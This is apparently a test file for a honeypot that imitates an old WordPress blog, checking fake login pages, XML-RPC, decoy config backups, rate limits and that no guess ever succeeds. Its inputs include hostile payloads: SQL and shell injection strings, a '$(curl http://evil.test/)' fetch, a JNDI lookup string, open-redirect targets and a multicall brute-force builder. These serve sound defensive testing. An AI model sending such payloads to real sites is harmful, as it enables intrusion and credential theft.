// The old blog that a made-up company forgot (blog.js).
import { test, mock } from "node:test";
import assert from "node:assert/strict";
import { DatabaseSync } from "node:sqlite";
import { withLabyrinth, forget } from "../src/index.js";
import { BLOG, blogOf } from "../src/blog.js";
import { blogAt } from "../src/maze.js";
import { logoOf, readStory, worldOf, enter } from "../src/world.js";
import { KEYS } from "../src/store.js";
import { TOKENS } from "./lint.mjs";

const SEED = "0123456789abcdef".repeat(4);
const TUESDAY = Date.UTC(2026, 11, 29, 9, 0, 0);
const HOUR = 3600000;
const LOGO = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64"><g><path fill="#0073aa" d="M4 31 L9 9z"/></g></svg>';
const STORY = {
  name: "Example Co", app: "floor", on: ["blog"],
  people: ["Ann", "Ben", "Cid", "Dan", "Eve", "Fay", "Gus"].map((name, i) => ({ name, role: i ? "Support" : "Operations" })),
  servers: [{ name: "floor-db-1", use: "Main database" }, { name: "floor-web-1", use: "Website" }],
};
console.log = () => {};
mock.timers.enable({ apis: ["Date"], now: TUESDAY });
test.beforeEach(() => (forget(), mock.timers.setTime(TUESDAY)));

function d1() {
  const db = new DatabaseSync(":memory:");
  const prepare = (text, args = []) => ({
    bind: (...more) => prepare(text, more),
    all: async () => ({ results: db.prepare(text).all(...args) }),
    run: async () => ({ meta: { changes: Number(db.prepare(text).run(...args).changes) } }),
  });
  return { db, prepare, batch: async (list) => { for (const s of list) await s.run(); } };
}
function firm({ story = STORY, seed = SEED, company = "firm.test", minotaur = true, usage = null, db } = {}) {
  const rows = [];
  const sites = { v: 1, sites: [{ host: "firm.test", name: "", at: 1, minotaur, api: minotaur, names: ["old", "staging"].map((name) => ({ name, at: 1 })) }] };
  return async (path, { ip = "203.0.113.9", ua = "x/1", headers = {}, body, method } = {}) => {
    const waits = [];
    const env = {
      LABYRINTH_SEED: seed, LABYRINTH_KEY: "k".repeat(40), LABYRINTH_COMPANY_HOSTS: company, LABYRINTH_DB: db,
      LABYRINTH_DELAY_MS: "2", LABYRINTH_MIN_DELAY_MS: "1", LABYRINTH_MAX_DELAY_MS: "3", LABYRINTH_NET_BURST: "100000", LABYRINTH_NET_DAY: "100000", LABYRINTH_DEEP_DAY: "100000",
      LABYRINTH_AE: { writeDataPoint: (row) => rows.push(row) },
      LABYRINTH_KV: { get: async (key) => (key === KEYS.sites ? sites : key === KEYS.usage ? usage : null) },
    };
    const before = rows.length;
    const url = path.startsWith("https:") ? path : `https://firm.test${path}`;
    const sends = body === undefined ? {} : { "content-type": "application/x-www-form-urlencoded", "content-length": String(new TextEncoder().encode(body).length) };
    const res = await withLabyrinth({ fetch: async () => new Response("the site", { status: 404 }) }, { story }).fetch(new Request(url, { method: method || (body === undefined ? "GET" : "POST"), body, headers: { "cf-connecting-ip": ip, "user-agent": ua, ...sends, ...headers } }), env, { waitUntil: (p) => waits.push(p) });
    const text = await res.text();
    await Promise.all(waits);
    const row = rows.length > before ? rows.at(-1) : null;
    return { status: res.status, text, headers: res.headers, none: text === "the site", kind: row ? row.blobs[1] : "", said: row ? row.blobs[19] : "" };
  };
}
const guess = (log, pwd = "x") => new URLSearchParams({ log, pwd, "wp-submit": "Log In", testcookie: "1" }).toString();
const call = (name, inner = "") => `<?xml version="1.0"?><methodCall><methodName>${name}</methodName><params>${inner}</params></methodCall>`;
const many = (n, user = "admin") => call("system.multicall", `<param><value><array><data>${`<value><struct><member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member><member><name>params</name><value><array><data><value><string>${user}</string></value><value><string>x</string></value></data></array></value></member></struct></value>`.repeat(n)}</data></array></value></param>`);
const its = (story = STORY, seed = SEED) => {
  enter(worldOf(seed, "firm.test", { story, hosts: "firm.test", wild: true }));
  const blog = blogOf(seed, "firm.test");
  enter(null);
  return blog;
};

test("the sign-in page has what the tools look for, and all that it is made of is there", async () => {
  const ask = firm({ story: { ...STORY, logo: LOGO } });
  const page = await ask("/wp-login.php");
  assert.equal(page.status, 200);
  assert.equal(page.kind, "blog");
  for (const part of ['name="log"', 'name="pwd"', 'name="wp-submit"', 'name="redirect_to"', 'name="testcookie"', 'id="loginform"', "Lost your password?", "Example Co", "Powered by WordPress"]) assert.ok(page.text.includes(part), part);
  assert.match(page.headers.get("set-cookie"), /^wordpress_test_cookie=/);
  assert.doesNotMatch(page.text, /<script|<iframe/);
  assert.match(page.headers.get("content-security-policy"), /sandbox allow-forms/);
  const styles = /<link rel='stylesheet' href='([^']+)'/.exec(page.text)[1].replaceAll("&amp;", "&");
  assert.ok(new URL(styles).hostname === "firm.test" && styles.endsWith(`ver=${its().version}`), styles);
  const css = await ask(styles);
  assert.match(css.headers.get("content-type"), /^text\/css/);
  for (const [, at] of css.text.matchAll(/url\(([^)]+)\)/g)) {
    const picture = await ask(new URL(at, styles).href);
    assert.match(picture.headers.get("content-type") || "", /^image\/svg/, at);
  }
  for (const re of TOKENS) assert.ok(!re.test(page.text + css.text), String(re));
});

test("without a logo of the owner's the name of the blog stands there, and nothing asks for one", async () => {
  const ask = firm();
  const page = await ask("/wp-login.php");
  assert.match(page.text, /<h1><a href="https:\/\/firm\.test\/">Example Co<\/a><\/h1>/);
  assert.ok(!(await ask("/wp-admin/load-styles.php?c=0")).text.includes("logo"));
  assert.ok((await ask("/wp-admin/images/wordpress-logo.svg")).none);
});

test("a logo is a drawing of shapes and nothing else", () => {
  assert.equal(logoOf(LOGO), LOGO);
  for (const bad of ["", null, 7, "<svg></svg>", LOGO.replace("<g>", "<g onload=x>"), LOGO.replace("<g>", "<script>"), LOGO.replace("<path ", '<path href="x" '), LOGO.replace("<g>", '<g style="x">'), LOGO + "<b>", LOGO.replace("M4", "M4".repeat(4000)), LOGO.replace("#0073aa", "url(//x.test)")]) assert.equal(logoOf(bad), "", String(bad).slice(0, 90));
  assert.equal(readStory({ ...STORY, logo: "<svg><script></svg>" }).logo, "");
});

test("nothing that is sent ever opens the blog", async () => {
  const { users } = its();
  const ask = firm();
  const names = [...users.map(({ login }) => login), users[0].name.toUpperCase(), "admin", "ann@firm.test", "' or 1=1 --", "<b>x</b>", "a".repeat(5000), "$(id)", ""];
  const bodies = [...names.flatMap((name) => [guess(name), guess(name, ""), guess(name, `${name}123`)]), guess("admin") + "&redirect_to=https://evil.test/", '{"log":"admin","pwd":"x"}', "log[]=admin&pwd[]=x", "", call("wp.getUsersBlogs", `<param><value>${users[0].login}</value></param>`), call("wp.uploadFile"), call("wp.newPost"), call("pingback.ping", "<param><value>http://evil.test/</value></param>"), call("system.listMethods"), many(3), many(3, users[0].login)];
  let n = 0;
  for (const path of ["/wp-login.php", "/wp-login.php?action=register", "/wp-login.php?redirect_to=https%3A%2F%2Fevil.test%2F", "/xmlrpc.php"]) {
    for (const body of bodies) {
      const res = await ask(path, { body, ip: `198.51.100.${n++ % 250}` });
      const at = `${path} ${body.slice(0, 60)}`;
      assert.ok(res.status < 300 || res.status > 399, `${at}: ${res.status}`);
      assert.equal(res.headers.get("location"), null, at);
      assert.doesNotMatch(res.headers.get("set-cookie") || "", /logged_in|wordpress_(?!test_cookie)/, at);
      assert.doesNotMatch(res.text, /isAdmin|blogid|dashboard|evil\.test|<b>x/i, at);
    }
  }
});

test("a name that is there gets another answer than one that is not, in the words of its version", async () => {
  const ask = firm();
  const { users, version } = its();
  const error = Number(version.slice(0, 3)) < 6.1 ? "<strong>Error</strong>: " : "<strong>Error:</strong> ";
  const there = await ask("/wp-login.php", { body: guess(users[1].login) });
  assert.ok(there.text.includes(`${error}The password you entered for the username <strong>${users[1].login}</strong> is incorrect.`));
  assert.ok(there.text.includes(`value="${users[1].login}"`));
  const not = await ask("/wp-login.php", { body: guess("admin") });
  assert.ok(not.text.includes(`${error}The username <strong>admin</strong> is not registered on this site.`));
  assert.match(there.said, /guess 1, a name that is there/);
  assert.match(not.said, /guess 2, an unknown name/);
  assert.ok((await ask("/wp-login.php", { body: guess("") })).text.includes("The username field is empty."));
  const lost = await ask("/wp-login.php?action=lostpassword");
  assert.ok(lost.text.includes('name="user_login"') && !lost.text.includes('name="pwd"'));
  const asked = (name) => ask("/wp-login.php?action=lostpassword", { body: new URLSearchParams({ user_login: name }).toString() });
  assert.ok((await asked("admin")).text.includes("There is no account with that username or email address."));
  assert.ok((await asked(users[0].login)).text.includes("The email could not be sent."));
});

test("the door for programs answers as such a door does", async () => {
  const ask = firm();
  const get = await ask("/xmlrpc.php");
  assert.deepEqual([get.status, get.text, get.headers.get("allow")], [405, "XML-RPC server accepts POST requests only.", "POST"]);
  const list = await ask("/xmlrpc.php", { body: call("system.listMethods") });
  assert.match(list.headers.get("content-type"), /^text\/xml/);
  assert.ok(list.text.includes("<string>wp.getUsersBlogs</string>") && list.text.includes("<string>system.multicall</string>"));
  assert.ok((await ask("/xmlrpc.php", { body: call("demo.sayHello") })).text.includes("<string>Hello!</string>"));
  assert.ok((await ask("/xmlrpc.php", { body: call("wp.getUsersBlogs") })).text.includes("<int>400</int>"));
  assert.ok((await ask("/xmlrpc.php?rsd")).text.includes("<engineName>WordPress</engineName>"));
  const one = await ask("/xmlrpc.php", { body: call("wp.getUsersBlogs", "<param><value><string>admin</string></value></param>") });
  assert.ok(one.status === 200 && one.text.includes("<int>403</int>") && one.text.includes("Incorrect username or password."));
  assert.equal((await ask("/xmlrpc.php", { body: many(40) })).text.split("<int>403</int>").length - 1, 40);
  assert.equal((await ask("/xmlrpc.php", { body: many(BLOG.calls + 40), ip: "198.51.100.7" })).text.split("<int>403</int>").length - 1, BLOG.calls);
  assert.ok((await ask("/xmlrpc.php", { body: call("x.y") })).text.includes("requested method x.y does not exist"));
  assert.ok((await ask("/xmlrpc.php", { body: "hello" })).text.includes("<int>-32700</int>"));
});

test("after 300 guesses in a day the visitor is locked out for a day, and so is one that would get there at once", async () => {
  const ask = firm({ db: d1() });
  for (let i = 0; i < BLOG.guesses; i++) assert.equal((await ask("/wp-login.php", { body: guess("admin", `p${i}`) })).status, 200, String(i));
  const last = await ask("/wp-login.php", { body: guess("admin") });
  assert.deepEqual([last.status, last.headers.get("retry-after")], [429, "86400"]);
  assert.ok(last.text.includes('href="https://firm.test/login"'));
  assert.equal((await ask("/wp-login.php")).status, 429);
  assert.equal((await ask("/xmlrpc.php", { body: many(1) })).status, 429);
  mock.timers.setTime(TUESDAY + 23 * HOUR);
  assert.equal((await ask("/wp-login.php", { body: guess("admin") })).status, 429);
  mock.timers.setTime(TUESDAY + 25 * HOUR);
  assert.equal((await ask("/wp-login.php", { body: guess("admin") })).status, 200);
  const other = firm({ db: d1() });
  assert.equal((await other("/xmlrpc.php", { body: many(200) })).status, 200);
  assert.equal((await other("/xmlrpc.php", { body: many(101) })).status, 429);
});

test("guessing uses up nothing that a visitor has for the rest of the maze", async () => {
  const ask = firm({ db: d1() });
  for (let i = 0; i < 160; i++) await ask("/wp-login.php", { body: guess("admin") });
  assert.equal((await ask("/portal/app.js.map")).status, 200);
});

test("a body of 5 MB is answered, and no more than its start is read", async () => {
  const ask = firm();
  const res = await ask("/wp-login.php", { body: guess("admin", "x".repeat(5e6)) });
  assert.ok([200, 429].includes(res.status) && !res.none);
});

test("what lies behind the sign-in sends there, and never anywhere else", async () => {
  const ask = firm();
  assert.deepEqual([(await ask("/wp-admin")).status, (await ask("/wp-admin")).headers.get("location")], [301, "https://firm.test/wp-admin/"]);
  for (const path of ["/wp-admin/", "/wp-admin/index.php", "/wp-admin/options-general.php?page=//evil.test", "/wp-admin/user/"]) {
    const res = await ask(path);
    assert.equal(res.status, 302, path);
    const to = new URL(res.headers.get("location"));
    assert.deepEqual([to.origin, to.pathname, to.searchParams.get("redirect_to")], ["https://firm.test", "/wp-login.php", `https://firm.test${path.split("?")[0]}`], path);
    assert.equal((await ask(to.href)).status, 200);
  }
  assert.ok((await ask("/wp-login.php?redirect_to=https%3A%2F%2Ffirm.test.evil.test%2Fwp-admin%2F")).text.includes('name="redirect_to" value="https://firm.test/wp-admin/"'));
  assert.equal((await ask("/wp-admin/admin-ajax.php")).text, "0");
  assert.ok((await ask("/wp-admin/css/nothing.css")).none);
  assert.equal(blogAt("/blog/wp-login.php"), "");
});

// All that is asked of such a blog, by both ways, with and without the switch.
const QUESTIONS = [["/wp-login.php"], ["/wp-login.php?action=register"], ["/xmlrpc.php"], ["/wp-admin"], ["/wp-admin/"], ["/wp-admin/admin-ajax.php"], ["/wp-admin/load-styles.php"], ["/wp-admin/images/wordpress-logo.svg"], ["/wp-includes/images/yes.svg"], ["/blog/wp-login.php"],
  ["/wp-login.php", { body: guess("admin") }], ["/wp-login.php", { body: guess("ann"), headers: { "sec-fetch-site": "same-origin" } }], ["/wp-login.php", { body: "" }], ["/xmlrpc.php", { body: many(2) }], ["/xmlrpc.php", { body: call("wp.x", "$(curl http://evil.test/)") }], ["/xmlrpc.php?x=${jndi:ldap://x}", { body: "x" }], ["/xmlrpc.php?x=${jndi:ldap://x}", { body: "x", headers: { "sec-fetch-site": "same-origin" } }], ["/xmlrpc.php", { body: "x", method: "PUT" }]];
const BEFORE = { "GET /wp-login.php": /scheduled maintenance/, "GET /xmlrpc.php": /accepts POST requests only/, "GET /wp-admin/": /scheduled maintenance/ };
test("where it is not switched on, or the company is not all made up, all of it is as it was", async () => {
  const off = { ...STORY, on: [] };
  const print = async (ask) => {
    const out = [];
    for (const [path, more = {}] of QUESTIONS) {
      forget();
      const { status, text, kind, headers } = await ask(path, more);
      out.push([more.method || (more.body === undefined ? "GET" : "POST"), path, status, kind, headers.get("location"), headers.get("set-cookie"), text]);
    }
    return out;
  };
  const places = { off: firm({ story: off }), "not made up": firm({ company: "" }), plain: firm({ company: "", minotaur: false }), "another name": (path, more) => firm()(`https://staging.firm.test${path}`, more), full: firm({ usage: { v: 1, day: "2026-12-29", share: 0.7 } }) };
  for (const [place, ask] of Object.entries(places)) {
    const all = await print(ask);
    for (const [method, path, , kind, , cookie, text] of all) {
      assert.notEqual(kind, "blog", `${place} ${method} ${path}`);
      assert.ok(!/wordpress/.test(cookie || ""), `${place} ${method} ${path}`);
      const was = BEFORE[`${method} ${path}`];
      if (was && place !== "another name") assert.match(text, was, `${place} ${method} ${path}`);
    }
  }
});

test("two installations have another version, other names or both", () => {
  const seen = new Set();
  for (let i = 0; i < 40; i++) {
    const { version, users } = its(STORY, `${String(i).padStart(4, "0")}${SEED.slice(4)}`);
    assert.equal(users.length, 2);
    assert.ok(!users.some(({ login }) => login === "admin"));
    seen.add(`${version} ${users.map(({ login }) => login).sort()}`);
  }
  assert.ok(seen.size > 25, String(seen.size));
});

test("no way of sending to the sign-in page, however it is spelled, is told that a password was right", async () => {
  const usage = { v: 1, day: Math.floor(TUESDAY / 86400000), requests: 90000 };
  for (const ask of [firm(), firm({ usage })]) {
    for (const path of ["/wp-login.php", "/WP-LOGIN.PHP", "/Wp-Login.php"]) {
      for (const method of ["POST", "PUT", "PATCH", "DELETE"]) {
        for (let i = 0; i < 60; i++) assert.doesNotMatch((await ask(path, { method, body: guess("admin", `p${i}`), ip: `198.51.100.${i}` })).text, /accepted/i, `${method} ${path}`);
      }
    }
  }
});

test("the news page leads to five posts from years ago, and all of it tells the same version", async () => {
  const ask = firm();
  const { version } = its();
  const news = await ask("/news/");
  assert.equal(news.status, 200);
  assert.ok(news.text.includes(`content="WordPress ${version}"`));
  const posts = [...new Set([...news.text.matchAll(/href="https:\/\/firm\.test(\/20\d\d\/\d\d\/[a-z0-9-]+\/)"/g)].map(([, at]) => at))];
  assert.equal(posts.length, 5);
  for (const at of posts) {
    const post = await ask(at);
    assert.ok(post.status === 200 && post.text.includes("Comments are closed.") && post.text.includes(version), at);
    assert.doesNotMatch(post.text, /<form|<script/, at);
  }
  assert.ok((await ask("/2022/01/no-such-post/")).none);
  const folder = await ask("/wp-content/uploads/");
  for (const [, name] of folder.text.matchAll(/href="(20\d\d\/)"/g)) assert.equal((await ask(`/wp-content/uploads/${name}`)).status, 200);
  assert.ok((await ask("/wp-content/uploads/2019/")).none);
});

test("who wrote a post is a name that the sign-in page knows", async () => {
  const ask = firm();
  const news = await ask("/news/");
  const posts = new Set([...news.text.matchAll(/href="https:\/\/firm\.test(\/20\d\d\/\d\d\/[a-z0-9-]+\/)"/g)].map(([, at]) => at));
  const names = new Set(JSON.parse((await ask("/wp-json/wp/v2/users")).text).map(({ slug }) => slug));
  for (const at of posts) names.add(/rel="author">([a-z]+)</.exec((await ask(at)).text)[1]);
  for (const [, name] of (await ask("/feed/")).text.matchAll(/<dc:creator><!\[CDATA\[([a-z]+)\]/g)) names.add(name);
  assert.equal(names.size, 2);
  for (const name of names) {
    const res = await ask("/wp-login.php", { body: guess(name) });
    assert.ok(res.text.includes(`The password you entered for the username <strong>${name}</strong> is incorrect.`), name);
    assert.equal((await ask(`/author/${name}/`)).status, 200);
  }
  assert.ok((await ask("/author/nobody/")).none);
});

test("the plugins tell one version everywhere, and one with holes only where the owner wants that", async () => {
  const told = async (ask) => {
    const out = {};
    for (const slug of ["translatepress-multilingual", "my-calendar", "elementskit-lite", "backwpup", "litespeed-cache"]) {
      const readme = await ask(`/wp-content/plugins/${slug}/readme.txt`);
      if (readme.none) continue;
      assert.match(readme.headers.get("content-type"), /^text\/plain/);
      out[slug] = /^Stable tag: ([\d.]+)$/m.exec(readme.text)[1];
      for (const name of ["", `${slug}.php`]) assert.deepEqual([(await ask(`/wp-content/plugins/${slug}/${name}`)).status, (await ask(`/wp-content/plugins/${slug}/${name}`)).text], [200, ""]);
      assert.ok((await ask(`/wp-content/plugins/${slug}/config.php`)).none);
    }
    const sheets = [...(await ask("/news/")).text.matchAll(/firm\.test(\/wp-content\/plugins\/([a-z-]+)\/[\w./-]+\.css)\?ver=([\d.]+)/g)];
    for (const [, at, slug, version] of sheets) {
      assert.equal(out[slug], version);
      assert.match((await ask(at)).headers.get("content-type"), /^text\/css/);
    }
    assert.equal(new Set(sheets.map(([, at]) => at.split("/").slice(4).join("/"))).size, sheets.length);
    return out;
  };
  const plain = await told(firm());
  const marked = await told(firm({ story: { ...STORY, marked: true } }));
  assert.equal(Object.keys(plain).length, 4);
  assert.deepEqual(Object.keys(plain), Object.keys(marked));
  for (const slug of Object.keys(plain)) assert.notEqual(plain[slug], marked[slug], slug);
  assert.ok((await firm()("/wp-content/plugins/not-there/readme.txt")).none);
});

test("all that the open folder shows is there, and no file of the blog holds a key or a password", async () => {
  const ask = firm();
  const seen = [];
  const walk = async (at) => {
    const page = await ask(at);
    assert.equal(page.status, 200, at);
    seen.push(page.text);
    for (const [, name] of page.text.matchAll(/<a href="([^".][^"]*)"/g)) {
      if (name.endsWith("/")) await walk(at + name);
      else {
        const file = await ask(at + name);
        assert.ok(file.status === 200 && file.text.startsWith("%PDF-"), at + name);
        seen.push(file.text);
      }
    }
  };
  await walk("/wp-content/uploads/");
  const log = await ask("/wp-content/debug.log");
  assert.ok(log.status === 200 && log.text.length < 65536 && log.text.split("\n").length > 100);
  seen.push(log.text, (await ask("/feed/")).text, (await ask("/wp-json/")).text, (await ask("/wp-json/wp/v2/posts")).text);
  for (const text of seen) assert.doesNotMatch(text, /password\s*[=:]|secret|api[_-]?key|AKIA|BEGIN [A-Z ]*PRIVATE/i);
});

test("the blog's own interface answers in its words, and takes nothing", async () => {
  const ask = firm();
  const code = async (at, more) => { const res = await ask(at, more); return [res.status, JSON.parse(res.text).code]; };
  assert.deepEqual(await code("/wp-json/wp/v2/users/me"), [401, "rest_not_logged_in"]);
  assert.deepEqual(await code("/wp-json/wp/v2/users/999"), [404, "rest_user_invalid_id"]);
  assert.deepEqual(await code("/wp-json/none/v1"), [404, "rest_no_route"]);
  assert.deepEqual(await code("/wp-json/wp/v2/users", { body: "username=a&password=b" }), [401, "rest_not_logged_in"]);
  assert.equal((await ask("/wp-admin/admin-ajax.php", { body: "action=x" })).text, "0");
});

test("an old copy of the blog's settings belongs to the same blog, and an info page is not there", async () => {
  const ask = firm();
  for (const end of [".bak", ".old", "~"]) {
    const copy = await ask(`/wp-config.php${end}`);
    assert.ok(copy.status === 200 && copy.kind === "blog" && copy.text.includes("define( 'DB_NAME', 'floor_news' );"), end);
  }
  assert.ok((await ask("/wp-admin/phpinfo.php")).none);
});

test("the old questions lead to the same people and posts", async () => {
  const ask = firm();
  const users = JSON.parse((await ask("/wp-json/wp/v2/users")).text);
  for (const { id, slug } of users) {
    const res = await ask(`/?author=${id}`);
    assert.deepEqual([res.status, res.headers.get("location")], [301, `https://firm.test/author/${slug}/`]);
  }
  assert.ok(users.some(({ id }) => id === 1));
  const ids = [...(await ask("/feed/")).text.matchAll(/\/\?p=(\d+)</g)].map(([, id]) => id);
  assert.equal(ids.length, 5);
  for (const id of ids) assert.match((await ask(`/?p=${id}`)).headers.get("location"), /^https:\/\/firm\.test\/2022\/\d\d\//);
  assert.ok((await ask("/?p=99999")).none && (await ask("/?author=77")).none && (await ask("/?utm_source=x")).none);
  assert.equal((await ask("/?rest_route=/wp/v2/users")).text, (await ask("/wp-json/wp/v2/users")).text);
  assert.equal((await ask("/?feed=rss2")).headers.get("location"), "https://firm.test/feed/");
  const map = await ask("/wp-sitemap.xml");
  for (const [, at] of map.text.matchAll(/<loc>([^<]+)</g)) for (const [, page] of (await ask(at)).text.matchAll(/<loc>([^<]+)</g)) assert.equal((await ask(page)).status, 200, page);
});

test("what every WordPress has is there, and no other trap answers in its folders", async () => {
  const ask = firm();
  const is = async (path, status, text, more) => {
    const res = await ask(path, more);
    assert.equal(res.status, status, path);
    assert.match(res.text, text, path);
    assert.equal(res.kind, "blog", path);
  };
  await is("/license.txt", 200, /GNU GENERAL PUBLIC LICENSE/);
  await is("/wp-cron.php", 200, /^$/);
  await is("/wp-includes/version.php", 200, /^$/);
  await is("/wp-includes/", 403, /403 Forbidden/);
  await is("/wp-includes/js/jquery/jquery.min.js", 200, /^\/\*! jQuery v3\.\d\.\d /);
  await is("/wp-includes/css/dist/block-library/style.min.css", 200, /wp-block/);
  await is("/wp-comments-post.php", 405, /^$/);
  await is("/wp-comments-post.php", 403, /comments are closed/, { body: "comment=hello&author=x" });
  await is("/wp-trackback.php", 200, /I really need an ID/);
  await is("/xmlrpc.php", 405, /POST requests only/, { method: "OPTIONS" });
  for (const path of ["/wp-includes/config.php", "/wp-includes/backup.zip", "/wp-content/plugins/none-such/config.php", "/wp-content/themes/other/style.css"]) assert.ok((await ask(path)).none, path);
});

test("the files are as old as the blog, and only pages without anything sent go without the strict headers", async () => {
  const ask = firm();
  for (const path of ["/wp-content/debug.log", "/wp-config.php.bak", "/license.txt", "/wp-content/plugins/backwpup/readme.txt", "/wp-content/themes/twentytwentyone/style.css"]) {
    const res = await ask(path);
    if (!res.none) assert.match(res.headers.get("last-modified"), / 2022 /, path);
  }
  for (const path of ["/news/", "/wp-json/", "/wp-sitemap.xml"]) assert.equal((await ask(path)).headers.get("last-modified"), null, path);
  for (const path of ["/news/", "/readme.html", "/author/" + its().users[0].login + "/"]) assert.equal((await ask(path)).headers.get("content-security-policy"), null, path);
  for (const more of [{}, { body: guess("<b>x</b>") }]) assert.match((await ask("/wp-login.php?redirect_to=x", more)).headers.get("content-security-policy"), /sandbox/);
  const copy = (await ask("/wp-config.php.bak")).text;
  assert.equal([...copy.matchAll(/^define\( '[A-Z_]+_(?:KEY|SALT)', +'[^'\\]{64}' \);$/gm)].length, 8);
  const [, prefix] = /table_prefix = '(wp\d\d_)'/.exec(copy);
  assert.ok((await ask("/wp-content/debug.log")).text.includes(`${prefix}options`));
});

test("with www. in front it sends to its one name, and does nothing where there is no such blog", async () => {
  const res = await firm()("https://www.firm.test/wp-login.php?action=register");
  assert.deepEqual([res.status, res.headers.get("location")], [301, "https://firm.test/wp-login.php?action=register"]);
  assert.notEqual((await firm({ story: { ...STORY, on: [] } })("https://www.firm.test/wp-login.php")).status, 301);
});

test("after 450 requests in a day all of the blog is shut for that visitor", async () => {
  const ask = firm({ db: d1() });
  for (let i = 0; i < 450; i++) assert.equal((await ask("/wp-json/")).status, 200, String(i));
  for (const path of ["/news/", "/feed/", "/wp-json/", "/wp-content/debug.log", "/wp-login.php", "/?author=1"]) assert.equal((await ask(path)).status, 429, path);
  assert.equal((await ask("/xmlrpc.php", { body: call("system.listMethods") })).status, 429);
  assert.equal((await ask("/news/", { ip: "198.51.100.9" })).status, 200);
  mock.timers.setTime(TUESDAY + 25 * HOUR);
  assert.equal((await ask("/news/")).status, 200);
});
